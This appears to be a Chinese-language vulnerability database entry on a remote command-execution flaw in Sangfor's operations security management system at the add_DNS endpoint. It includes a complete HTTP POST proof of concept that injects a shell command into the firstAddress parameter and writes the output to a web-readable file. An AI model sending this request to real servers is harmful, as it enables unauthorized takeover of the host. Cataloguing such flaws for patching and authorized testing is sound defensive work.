---
title: 深信服运维安全管理系统 /fort/system;help/netConfig/add_DNS 命令执行漏洞
cve: ''
severity: 高危
type: 代码执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/bgnCUk5bO_PKFEc6Rz0BJ_nvFaZd5-f8bLZ-1OX_7bZ_4pcTVJySAKyM43RI5st3TiiVTaayFnEBgNdc7fYs6isf2X8OWSZdj9hlIlb2ZxsLOVGyDo3h9m2GILzaRa4SCiEnI_xSIFLOcj-2dSds-trVpA
references:
- https://mrxn.net/jswz/sangfor_osm-netConfig-add_DNS-rce.html
- https://security.zone.ci/secarticles/wx/497699.html
- https://www.gm7.org/archives/42322
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://blog.csdn.net/murphysec/article/details/149082475
---

# 深信服运维安全管理系统 /fort/system;help/netConfig/add_DNS 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bgnCUk5bO_PKFEc6Rz0BJ_nvFaZd5-f8bLZ-1OX_7bZ_4pcTVJySAKyM43RI5st3TiiVTaayFnEBgNdc7fYs6isf2X8OWSZdj9hlIlb2ZxsLOVGyDo3h9m2GILzaRa4SCiEnI_xSIFLOcj-2dSds-trVpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：代码执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统 help/netConfig/add_DNS 接口存在远程命令执行漏洞，攻击者可通过构造恶意的 POST 请求，在 firstAddress 或 prepareAddress 参数中注入系统命令，命令执行结果会被写入到 /usr/local/tomcat/webapps/fort/trust/version/hello1.txt 文件中，攻击者可通过访问该文件获取命令执行结果，进而控制整个服务器。

## PoC

```http
POST /fort/system;help/netConfig/add_DNS HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 114
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: keep-alive

firstAddress=%3Bid%20%7C%20tee%20/usr/local/tomcat/webapps/fort/trust/version/hello1.txt%3B&prepareAddress=8.8.8.8
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-fort-system-help-netconfig-add-dns-命令执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-fort-system-help-netconfig-add-dns-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/sangfor_osm-netConfig-add_DNS-rce.html
- https://security.zone.ci/secarticles/wx/497699.html
- https://www.gm7.org/archives/42322
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://blog.csdn.net/murphysec/article/details/149082475
